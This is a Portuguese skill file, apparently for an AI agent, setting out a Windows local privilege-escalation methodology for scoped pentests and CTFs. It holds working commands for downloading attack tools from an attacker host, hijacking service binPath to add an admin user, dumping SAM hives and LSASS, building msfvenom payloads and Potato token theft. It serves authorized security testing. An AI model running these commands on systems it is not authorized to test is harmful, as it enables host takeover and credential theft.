---
name: privesc-windows
description: >
  Avalie elevação local user→SYSTEM em Windows após foothold: tokens, serviços, ACLs,
  UAC, tarefas e AlwaysInstallElevated. Para domínio use active-directory; depois use
  post-exploitation.
---

# Privesc Windows Skill

Metodologia de escalonamento **local** de privilégio em Windows: sair de um contexto de usuário
comum e chegar a `NT AUTHORITY\SYSTEM` ou a um administrador local. O foco é **detectar o vetor
antes de disparar exploit**: cada classe tem um sinal de enumeração barato que diz se ela existe
naquele host. Não é dump de payloads — é a ordem de trabalho e os critérios de decisão.

Regra central: **`whoami /priv` e `whoami /groups` primeiro**. Metade dos privescs de Windows em
CTF caem num privilégio já habilitado no token (`SeImpersonate`, `SeBackup`, `SeDebug`) e você
perde horas em outro vetor por não ter lido o token no primeiro minuto.

---

## Quando usar e quando não usar

**Use** quando já há execução como usuário comum ou conta de serviço em host Windows em escopo e a pergunta é a elevação local até SYSTEM ou administrador local.

**Não use:**

| Situação | Vai para |
|---|---|
| Host Linux | `privesc-linux` |
| O caminho é de domínio: Kerberos, ACL de AD, ADCS, trusts, DCSync | `active-directory` |
| Já é SYSTEM/admin e a pergunta é coleta e uso de credenciais, lateral, persistência ou rollback | `post-exploitation` |
| Rede ou serviço interno inalcançável a partir do atacante | `pivoting-tunneling` |
| Gerar e entregar o executável, MSI ou DLL de teste, com listener e limpeza | `payload-delivery` |
| Escolher CVE por build e patch, com fonte atual | `cve-watch` |
| Travou fora da elevação local, sem próximo passo | `progression` |

---

## Entrada exigida

| Entrada | Se faltar |
|---|---|
| Host em escopo e elevação local permitida em `docs/engagement-contract.md` (em CTF, o regulamento da plataforma) | Pare: preencha o contrato ou volte a `engagement-recon` |
| Execução de comando no host como usuário comum ou conta de serviço | Sem acesso, a skill não se aplica |
| Saída de `whoami /priv` e `whoami /groups` | Rode antes de qualquer outra coisa (seção 3.2) |
| Via de transferência e pasta gravável para as ferramentas (seção 3.3) | Fique na enumeração manual com os nativos |
| Para vetor que altera serviço, binário, task ou registro: modificação permitida no contrato e rollback anotado | Não altere; registre a precondição confirmada como vetor não disparado |
| Para kernel exploit: permissão explícita e tolerância a instabilidade do host | Não execute; registre como vetor candidato não testado |

---

## 1. Conceitos mínimos

- **Token e privilégios.** Todo processo carrega um access token com uma lista de *privileges*.
  Alguns valem privesc quase direto quando **habilitados** (aparecem em `whoami /priv` como
  `Enabled`): `SeImpersonatePrivilege` e `SeAssignPrimaryTokenPrivilege` (impersonar token de
  SYSTEM → Potato family), `SeBackupPrivilege`/`SeRestorePrivilege` (ler/escrever qualquer arquivo,
  inclusive as hives SAM/SYSTEM), `SeDebugPrivilege` (abrir qualquer processo → dump de LSASS,
  roubo de token), `SeTakeOwnershipPrivilege` (assumir dono de objeto), `SeLoadDriverPrivilege`
  (carregar driver → kernel). Contas de serviço (IIS, MSSQL, `LOCAL SERVICE`, `NETWORK SERVICE`)
  costumam ter `SeImpersonate` — por isso web/DB → SYSTEM é tão comum.
- **Integrity levels.** O processo roda num nível de integridade: `Low` < `Medium` < `High` <
  `System`. Usuário comum interativo roda em `Medium`; admin com UAC ativo roda em `Medium` até
  elevar para `High`. Cheque com `whoami /groups` (procure `Mandatory Label\...`). Um shell
  `Medium` de um usuário que é membro de `Administrators` **não é** o mesmo que SYSTEM: falta
  elevar (seção 4.10).
- **UAC (User Account Control).** Separa o token do admin em dois: um filtrado (Medium) e um cheio
  (High). Estar no grupo `Administrators` mas em processo Medium significa que você precisa de um
  **bypass de UAC** para usar o token cheio — isso é elevação admin→admin, não user→admin.
- **Serviços.** Serviços do Windows rodam tipicamente como SYSTEM. Se você controla **o binário
  que o serviço executa**, **o caminho até ele**, ou **a configuração do serviço** (`binPath`),
  você executa código como SYSTEM. Daí a família de vetores de serviço (4.2–4.4).
- **admin ≠ SYSTEM.** Administrador local é o alvo suficiente para a maioria dos objetivos (ler
  SAM, instalar serviço, dumpar LSASS). SYSTEM é o teto. Muitos vetores dão SYSTEM direto; outros
  dão admin, e de admin você vira SYSTEM trivialmente (serviço, `PsExec -s`, task como SYSTEM).

### 1.1 Mapa rápido: privilégio habilitado → vetor

Quando `whoami /priv` mostra um destes como `Enabled`, você já tem o vetor — não enumere mais nada
antes de tentá-lo:

| Privilégio | O que entrega | Caminho | Seção |
|---|---|---|---|
| `SeImpersonatePrivilege` | Impersonar token de SYSTEM | Potato family | 4.1 |
| `SeAssignPrimaryTokenPrivilege` | Idem (atribuir token primário) | Potato family | 4.1 |
| `SeBackupPrivilege` | Ler qualquer arquivo (ignora ACL) | Hives SAM/SYSTEM → secretsdump | 4.7 |
| `SeRestorePrivilege` | Escrever qualquer arquivo/registro | Sobrescrever serviço/auto-run | 4.7 |
| `SeDebugPrivilege` | Abrir qualquer processo | Dump de LSASS / roubo de token | 4.7 |
| `SeTakeOwnershipPrivilege` | Assumir posse de objeto | `takeown`/`icacls` → reconfigurar | 4.7 |
| `SeLoadDriverPrivilege` | Carregar driver | Driver vulnerável → kernel | 4.11 |

Os demais privilégios (`SeChangeNotify`, `SeShutdown`, `SeUndock`...) são padrão de usuário e não
elevam. Se nenhum da tabela estiver habilitado, siga para os vetores de configuração (seção 4).

---

## 2. Ferramentas essenciais

| Ferramenta | Uso principal |
|---|---|
| `whoami /priv`, `whoami /groups`, `whoami /all` | Primeiro comando: privilégios, grupos e integridade do token atual |
| `winPEASx64.exe` / `winPEASany.exe` | Enumeração automatizada completa (serviços, perms, creds, patches) |
| `PowerUp.ps1` (PowerSploit) | Checks de privesc em PowerShell: `Invoke-AllChecks` |
| `SharpUp.exe` (GhostPack) | Versão .NET do PowerUp: `SharpUp.exe audit` |
| `Seatbelt.exe` (GhostPack) | Coleta de contexto host/usuário: `Seatbelt.exe -group=all` |
| `PrivescCheck.ps1` | Enumeração PowerShell sem dependências externas |
| `accesschk.exe` (Sysinternals) | Conferir ACL de serviços, arquivos, diretórios, registro |
| `sc.exe`, `wmic`, `reg.exe`, `schtasks` | Nativos: consultar e reconfigurar serviços, tasks, registro |
| `PrintSpoofer` / `GodPotato` / `JuicyPotato` | Abuso de `SeImpersonate` (Potato family) → SYSTEM |
| Metasploit `local_exploit_suggester` | Sugere kernel/privesc exploits a partir da sessão |
| `impacket-secretsdump`, `mimikatz` | Pós-coleta de creds (→ `post-exploitation`) |

Transfira binários pela via já aberta (SMB, HTTP com `certutil`/`iwr`, upload do C2). Prefira as
builds oficiais do PEASS-ng e do GhostPack; não rode binário de origem duvidosa no alvo.

> **Nota de uso.** `accesschk.exe` antigo exige `/accepteula` na primeira execução. winPEAS e
> PowerUp são barulhentos (tocam muitos arquivos/registro) — em engajamento com monitoração,
> prefira a enumeração manual direcionada da seção 3.

> **Estado de verificação (2026-11-26).** `conferido` (opções batem com `--help`, sem execução contra alvo) em Kali Rolling: `msfvenom` do Metasploit 6.5.7 (payload `windows/x64/exec`; formatos `exe`, `msi`, `dll`), módulos `post/multi/recon/local_exploit_suggester` e `exploit/windows/local/bypassuac_*`, `impacket-secretsdump` 0.13.1 (`-sam`, `-system`, `LOCAL`), `impacket-smbserver` (`shareName sharePath`), `python3 -m http.server`; por leitura do arquivo, `PowerUp.ps1` do PowerSploit 3.0.0 (`Invoke-AllChecks` é alias de `Invoke-PrivescAudit`; `Get-ModifiableService`, `Get-RegistryAlwaysInstallElevated`). `não instalado` no sistema de conferência: SharpUp, Seatbelt, PrivescCheck, accesschk, Potatos, WES-NG. `não verificado`: todo comando que roda no Windows (`whoami`, `sc`, `wmic`, `reg`, `schtasks`, `accesschk`, `certutil`, `msiexec`, argumentos de winPEAS, Potatos, mimikatz) — sem host Windows na conferência. Em outro sistema ou versão, confira a ajuda (`/?`, `--help`, `Get-Help`) antes de usar.

---

## 3. Enumeração: automatizada vs manual

### 3.1 Automatizada (rápida, ampla)
Rode uma passada ampla logo após o foothold e leia o resumo:

```
winPEASx64.exe quiet cmd fast        # saída enxuta; "fast" pula checks lentos
powershell -ep bypass -c "Import-Module .\PowerUp.ps1; Invoke-AllChecks"
SharpUp.exe audit
powershell -ep bypass -c ". .\PrivescCheck.ps1; Invoke-PrivescCheck -Extended"
```

winPEAS/PowerUp destacam em cor/categoria os achados de alto valor (serviço gravável, unquoted
path, AlwaysInstallElevated, creds em registro). Trate o resultado como **lista de candidatos a
confirmar**, não como verdade final — automatizado dá falso-positivo e falso-negativo.

### 3.2 Manual (confirma e cobre o que o automatizado perdeu)
O mínimo que você roda à mão, sempre, começando pelo token:

```
whoami /priv                         # privilégios do token (SeImpersonate, SeBackup, SeDebug...)
whoami /groups                       # grupos e integrity level
whoami /all                          # tudo, inclusive SID
systeminfo                           # build/patch level (insumo do kernel exploit)
hostname & echo %USERNAME%
net user & net localgroup administrators
sc query state= all                  # serviços (estado); sc qc <nome> p/ config de um
wmic qfe get HotFixID,InstalledOn    # patches aplicados (gap de kernel exploit)
cmdkey /list                         # credenciais salvas reutilizáveis
```

A enumeração manual do token é o filtro mais rentável: se `whoami /priv` mostra `SeImpersonate`
ou `SeBackup`/`SeDebug` como `Enabled`, vá direto ao vetor correspondente (4.1 / 4.7) antes de
qualquer outra coisa.

### 3.3 Transferência de ferramentas para o alvo

winPEAS, accesschk e as Potato precisam chegar ao host. Use a via já aberta:

```
# HTTP (servidor na sua máquina: python3 -m http.server 80)
certutil -urlcache -split -f http://10.10.14.1/winPEASx64.exe C:\Windows\Temp\wp.exe
powershell -c "iwr http://10.10.14.1/PrintSpoofer.exe -OutFile C:\Windows\Temp\ps.exe"

# SMB (impacket-smbserver share . na sua máquina)
copy \\10.10.14.1\share\accesschk.exe C:\Windows\Temp\
```

Prefira `C:\Windows\Temp` ou a pasta gravável do usuário. Para cargas .NET (SharpUp, GodPotato),
confirme a versão do .NET do alvo; para scripts PowerShell, `-ep bypass` evita a política de
execução sem tocar na configuração global.

---

## 4. Vetores — detectar e abusar

Para cada classe: **como detectar** (sinal barato de enumeração) e **como abusar** (método público,
por nome — sem colar payload inteiro). Trabalhe-os na ordem de custo/probabilidade da seção 6.

### 4.1 Token impersonation (SeImpersonate → Potato family)

**Detectar:** `whoami /priv` mostra `SeImpersonatePrivilege` e/ou `SeAssignPrimaryTokenPrivilege`
como `Enabled`. Típico de contas de serviço (IIS `apppool`, `mssql`, `LOCAL/NETWORK SERVICE`).

**Abusar:** a família "Potato" força um serviço SYSTEM a autenticar de volta e rouba o token. Qual
usar depende da build:
- **PrintSpoofer** — abusa do spooler (named pipe). Funciona em Windows 10/Server 2016–2019 onde
  o JuicyPotato já não serve. Uso típico: `PrintSpoofer.exe -i -c cmd` (shell interativo) ou
  `-c "comando"`.
- **GodPotato** — mais moderno e abrangente (usa DCOM/RPC); cobre Server 2012–2022 e Win10/11.
  Uso típico: `GodPotato.exe -cmd "cmd /c whoami"`. É o primeiro a tentar hoje em dia.
- **JuicyPotato** — clássico, depende de um CLSID e de porta DCOM; **não** funciona a partir de
  Server 2019/Win10 1809. Útil em alvos mais antigos.
- **RoguePotato / SharpEfsPotato / PrintNotifyPotato** — variantes para quando o spooler está
  desabilitado ou a build quebrou a técnica anterior.

Estratégia prática: tente **GodPotato → PrintSpoofer → (alvo antigo) JuicyPotato**, confirmando com
`whoami` que o comando rodou como `NT AUTHORITY\SYSTEM`.

### 4.2 Unquoted service paths

**Detectar:** serviço cujo `ImagePath` tem espaço **e não está entre aspas**. O Windows tenta
executar cada prefixo até o primeiro espaço (`C:\Program.exe`, depois `C:\Program Files\App.exe`…).

```
wmic service get name,pathname,startmode | findstr /i "auto" | findstr /i /v "c:\windows\\" | findstr /i /v """
```

(Lista serviços auto-start com caminho não entre aspas fora de `C:\Windows`.)

**Abusar:** se você tem **permissão de escrita** num diretório intermediário do caminho (confirme
com `accesschk`), plante um executável com o nome do prefixo. Ex.: caminho
`C:\Program Files\Some App\service.exe` com escrita em `C:\Program Files\` → plante
`C:\Program Files\Some.exe`. Reinicie o serviço (`sc stop`/`sc start`, ou reboot se tiver direito)
e ele executa seu binário como SYSTEM. Gere o executável com `msfvenom -p windows/x64/exec
CMD='...' -f exe` ou um adicionador de usuário local.

### 4.3 Weak service permissions (binPath reconfigurável)

**Detectar:** seu usuário tem direito `SERVICE_CHANGE_CONFIG` sobre um serviço que roda como SYSTEM.

```
accesschk.exe -accepteula -uwcqv "Users" *
accesschk.exe -accepteula -uwcqv "%USERNAME%" *
```

(`-u` sem erros, `-w` só graváveis, `-c` nome de serviço, `-q` sem banner, `-v` verbose.) PowerUp
reporta isto como `Modifiable` em `Get-ModifiableService`.

**Abusar:** reaponte o `binPath` do serviço para o comando que você quer e reinicie:

```
sc config <servico> binPath= "C:\caminho\payload.exe"      # espaço após binPath= é obrigatório
sc stop <servico> & sc start <servico>
```

Para só criar um admin local: `binPath= "cmd /c net user hacker Pass123! /add && net localgroup
administrators hacker /add"`. O serviço pode falhar ao "iniciar" mas o comando roda como SYSTEM.

### 4.4 Binário de serviço gravável

**Detectar:** você tem escrita **sobre o próprio .exe** do serviço (não o caminho, o arquivo).

```
accesschk.exe -accepteula -quvw "C:\Program Files\App\service.exe"
```

**Abusar:** substitua o binário (faça backup do original), reinicie o serviço, restaure depois.
Mesmo princípio: executado como a conta do serviço (normalmente SYSTEM).

### 4.5 AlwaysInstallElevated

**Detectar:** as duas chaves abaixo valem `1`. **Precisa das duas** (HKLM e HKCU):

```
reg query HKLM\Software\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKCU\Software\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
```

**Validar em laboratório autorizado:** um MSI de prova pode executar um
comando benigno no contexto elevado. Registre o artefato criado e remova-o
depois; não crie usuário administrador para demonstrar a falha:

```
msfvenom -p windows/x64/exec CMD='cmd /c whoami > C:\Windows\Temp\aie-proof.txt' -f msi -o proof.msi
msiexec /quiet /qn /i proof.msi
type C:\Windows\Temp\aie-proof.txt
del C:\Windows\Temp\aie-proof.txt
```

PowerUp: `Get-RegistryAlwaysInstallElevated` detecta a condição. Verifique a
disponibilidade do formato MSI na versão instalada de `msfvenom` antes de gerar.

### 4.6 DLL hijacking / PATH gravável

**Detectar:** (a) um serviço ou aplicação privilegiada carrega uma DLL por nome que não existe no
diretório esperado, e você pode escrever nesse diretório; ou (b) há um diretório **gravável** cedo
no `PATH` do sistema:

```
echo %PATH%            # (cmd)   procure entradas graváveis por Users
$env:Path -split ';'   # (PowerShell)
accesschk.exe -accepteula -uwdqs "Users" C:\caminho\do\PATH
```

**Abusar:** plante uma DLL maliciosa com o nome que o processo procura (ordem de busca do Windows)
no diretório gravável; quando o serviço reinicia/carrega, sua DLL executa no contexto dele. Gere
com `msfvenom -f dll`. Confirme a DLL faltante com Process Monitor (`NAME NOT FOUND` em `.dll`)
quando possível.

### 4.7 SeBackup / SeRestore / SeDebug / SeTakeOwnership

**Detectar:** `whoami /priv` mostra um desses `Enabled`.

**Abusar (por privilégio):**
- `SeBackupPrivilege` — lê qualquer arquivo ignorando a ACL. Copie as hives e extraia as hashes:
  `reg save hklm\sam sam.hive` + `reg save hklm\system system.hive` (ou via `robocopy /b`,
  `diskshadow`), depois `impacket-secretsdump -sam sam.hive -system system.hive LOCAL`. Isso dá a
  hash do admin local → pass-the-hash (ver `post-exploitation`).
- `SeRestorePrivilege` — escreve qualquer arquivo/registro → sobrescrever binário de serviço ou
  chaves de auto-run.
- `SeDebugPrivilege` — abre qualquer processo → dump de LSASS (`procdump -ma lsass.exe`) ou roubo
  de token de um processo SYSTEM (mimikatz `token::elevate`, PowerShell `Get-System`).
- `SeTakeOwnershipPrivilege` — assuma a posse de um arquivo de serviço/registro
  (`takeown`/`icacls`) e reconfigure.

A coleta e o uso das credenciais extraídas são **pós-exploração**; esta skill só abre a porta.

### 4.8 Scheduled tasks graváveis e autoruns

**Detectar:** tarefas agendadas que rodam como SYSTEM/admin e cujo binário/script você pode
escrever; ou chaves de auto-run graváveis.

```
schtasks /query /fo LIST /v | findstr /i "TaskName Run As User"
accesschk.exe -accepteula -quvw "C:\caminho\do\script\da\task"
reg query HKLM\Software\Microsoft\Windows\CurrentVersion\Run
```

**Abusar:** substitua o script/binário que a task executa; aguarde o gatilho (horário/evento) ou
dispare com `schtasks /run /tn <nome>` se tiver direito. Executa no contexto da task.

### 4.9 Credenciais no host (registro, autologon, arquivos)

**Detectar e abusar** (método público; o uso fica em `post-exploitation`):
- **Autologon** em claro no registro:
  `reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon"` → `DefaultUserName` /
  `DefaultPassword`.
- **Senhas espalhadas** no registro: `reg query HKLM /f password /t REG_SZ /s` (e HKCU).
- **Credenciais salvas** reutilizáveis: `cmdkey /list` → `runas /savecred /user:ADMIN "comando"`.
- **Arquivos de instalação/unattended**: `C:\Windows\Panther\Unattend.xml`, `sysprep.inf`,
  `sysprep.xml`, `web.config`, `.config`, histórico do PowerShell
  (`ConsoleHost_history.txt`). winPEAS varre esses caminhos automaticamente.
- **SAM/LSASS** (hashes): mencionado em 4.7 e aprofundado em pós-exploração.

### 4.10 UAC bypass (admin → admin, Medium → High)

**Quando se aplica:** você já é membro de `Administrators`, mas seu processo está em integridade
`Medium` (confirme com `whoami /groups`). Não é user→admin; é destravar o token cheio.

**Detectar:** `whoami /groups` mostra o grupo `Administrators`, e `whoami /priv` está "pobre"
(sem `SeDebug` etc. habilitados) — sinal de token filtrado pelo UAC.

**Abusar (conceito, técnica conhecida):** famílias de bypass abusam de binários auto-elevados da
Microsoft (`fodhelper.exe`, `computerdefaults.exe`, `eventvwr.exe`, `sdclt.exe`) que leem um
registro gravável pelo usuário e executam o que estiver lá. O conjunto de referência é o
**UACME** (hfiref0x) — consulte a técnica adequada à build. Metasploit traz módulos
`exploit/windows/local/bypassuac_*`. Depois do bypass você tem um processo `High` com token cheio.

### 4.11 Kernel exploits (último recurso)

**Quando considerar:** nenhum vetor de configuração acima existe, **e** `systeminfo`/`wmic qfe`
mostram um host desatualizado (gap de patch). Kernel exploit é instável — pode derrubar o alvo —
então é o **último** da fila, não o primeiro.

**Detectar:** rode o sugeridor a partir da sessão:

```
# Metasploit, com uma sessão (meterpreter) aberta:
use post/multi/recon/local_exploit_suggester
set SESSION <id>
run
```

Fora do Metasploit, cruze `systeminfo` com um comparador de patches público (ex.: Watson/
WES-NG alimentado pela lista de hotfixes) para listar CVEs candidatas.

**Abusar:** use a PoC pública da CVE sugerida compatível com a build/arquitetura exata. CTFs
clássicos caem em famílias como MS16-032, MS15-051, PrintNightmare e afins — confirme a build antes
de disparar. Prefira exploit de configuração sempre que existir; kernel só quando o resto esgotou.

---

## 5. Critérios de veredito

- **Vetor confirmado:** a enumeração provou a **precondição** do vetor (privilégio `Enabled`, ACL
  gravável confirmada por `accesschk`, as duas chaves de AlwaysInstallElevated em `1`, etc.) — não
  "o winPEAS pintou de vermelho", e sim o sinal verificado à mão.
- **Privesc alcançado:** você executou um comando e `whoami` retornou `NT AUTHORITY\SYSTEM` **ou**
  um membro de `Administrators` em processo `High`. Capture a prova (`whoami /all`).
- **Falso-positivo:** o automatizado apontou o vetor mas a precondição não se confirma (sem escrita
  real, serviço não reinicia, chave só num hive). Descarte com evidência e siga.
- **Esgotado (raro):** token sem privilégio útil, nenhum serviço/task/registro gravável, sem
  AlwaysInstallElevated, sem creds no host, host totalmente corrigido. Só então kernel exploit; se
  nem isso, reabra a enumeração de credenciais e pivot (`post-exploitation`,
  `progression`).

---

## 6. Fluxo resumido

1. **Token primeiro:** `whoami /priv` + `whoami /groups` + `whoami /all`. Privilégio útil
   habilitado? → vá direto ao vetor (4.1 SeImpersonate, 4.7 SeBackup/SeDebug).
2. Já é membro de `Administrators` em Medium? → é UAC bypass (4.10), não user→admin.
3. Passada automatizada ampla (winPEAS/PowerUp/SharpUp) + manual mínima (seção 3.2).
4. Trabalhe os vetores de **configuração** por custo/probabilidade:
   serviços (4.2–4.4) → AlwaysInstallElevated (4.5) → scheduled tasks/autoruns (4.8) →
   DLL/PATH (4.6) → credenciais no host (4.9).
5. Cada candidato: **confirme a precondição** com `accesschk`/`reg query` antes de disparar.
6. Nada de configuração cedeu? Kernel exploit (4.11) com `local_exploit_suggester`, por último.
7. Alcançou SYSTEM/admin? Prove com `whoami /all` e passe a bola para pós-exploração.

---

## 7. Armadilhas e erros comuns

- **Não ler `whoami /priv` primeiro.** É o erro número um. `SeImpersonate`/`SeBackup`/`SeDebug`
  habilitado é privesc quase direto — horas perdidas em outro vetor por pular o token.
- **Confundir admin com SYSTEM, e High com Medium.** Membro de `Administrators` num processo
  `Medium` ainda não tem o poder: falta elevar (UAC bypass). `whoami /groups` desfaz a confusão.
- **Confiar cego no winPEAS/PowerUp.** São geradores de candidatos. Todo achado se confirma à mão
  com `accesschk`/`reg query` antes de gastar um disparo (e de fazer barulho).
- **Esquecer o espaço em `binPath= `.** `sc config svc binPath= "..."` exige o espaço após o `=`;
  sem ele o comando falha silenciosamente.
- **Errar a Potato pela build.** JuicyPotato morre a partir de Server 2019/Win10 1809. Use GodPotato
  ou PrintSpoofer nas builds modernas; não insista no clássico.
- **Só uma das chaves de AlwaysInstallElevated.** Precisa de HKLM **e** HKCU em `1`; uma só não
  eleva.
- **Kernel exploit cedo demais.** É instável e pode derrubar o alvo. Só depois que todos os vetores
  de configuração esgotaram, e com a build conferida.
- **Esquecer de reverter.** Trocou `binPath`, binário de serviço ou script de task? Restaure o
  original depois — num pentest real a estabilidade do serviço importa.
- **Não reusar a hash.** Extraiu SAM/LSASS e parou: a hash do admin local costuma abrir outros
  hosts (pass-the-hash). → `post-exploitation`.

---

## 8. Critério de saída

- Um comando retornou `NT AUTHORITY\SYSTEM`, ou um membro de `Administrators` em processo `High`,
  com `whoami /all` capturado e a precondição do vetor no registro de evidência de
  `docs/engagement-contract.md`; **ou**
- o estado "Esgotado" da seção 5 foi atingido, com cada vetor descartado por evidência.
- Nos dois casos: o que foi alterado ou deixado no host (`binPath`, binário de serviço, script de
  task, chaves de registro, arquivos de prova, ferramentas enviadas) foi restaurado ou está listado
  com o rollback.
- Pare antes disso quando: o host ou um serviço ficar instável; uma condição de parada do contrato
  for atingida; ou só restar kernel exploit sem permissão para rodá-lo.

---

## 9. Próxima skill

| Resultado | Vai para |
|---|---|
| SYSTEM ou admin local obtido | `post-exploitation` |
| Host é de domínio e o próximo passo é de domínio | `active-directory` |
| Rede ou serviço interno descobertos na enumeração | `pivoting-tunneling` |
| Build e patches pedem escolha de CVE com fonte atual | `cve-watch` |
| Esgotado (seção 5) | `progression`; para reabrir a enumeração de credenciais, `post-exploitation` |
| Caminho registrado, pronto para o relatório | `report-retest` |

---

## 10. Referências

- [HackTricks — Windows Local Privilege Escalation](https://book.hacktricks.xyz/windows-hardening/windows-local-privilege-escalation)
- [PayloadsAllTheThings — Windows Privilege Escalation](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Windows%20-%20Privilege%20Escalation.md)
- [PEASS-ng (winPEAS)](https://github.com/carlospolop/PEASS-ng)
- [PowerSploit — PowerUp](https://github.com/PowerShellMafia/PowerSploit) e [GhostPack — SharpUp/Seatbelt](https://github.com/GhostPack)
- [PrivescCheck — itm4n](https://github.com/itm4n/PrivescCheck)
- [PrintSpoofer](https://github.com/itm4n/PrintSpoofer), [GodPotato](https://github.com/BeichenDream/GodPotato), [JuicyPotato](https://github.com/ohpe/juicy-potato)
- [UACME — hfiref0x](https://github.com/hfiref0x/UACME) (bypass de UAC) e [WES-NG](https://github.com/bitsadmin/wesng) (gap de patch/kernel)
- [FuzzySecurity — Windows Privilege Escalation Fundamentals](https://www.fuzzysecurity.com/tutorials/16.html)
- [absolomb — Windows Privilege Escalation Guide](https://www.absolomb.com/2018-01-26-Windows-Privilege-Escalation-Guide/)
- Skills correlatas: `post-exploitation` (SAM/LSASS, pass-the-hash, lateral movement),
  `progression`, `pivoting-tunneling`, `cve-watch`.
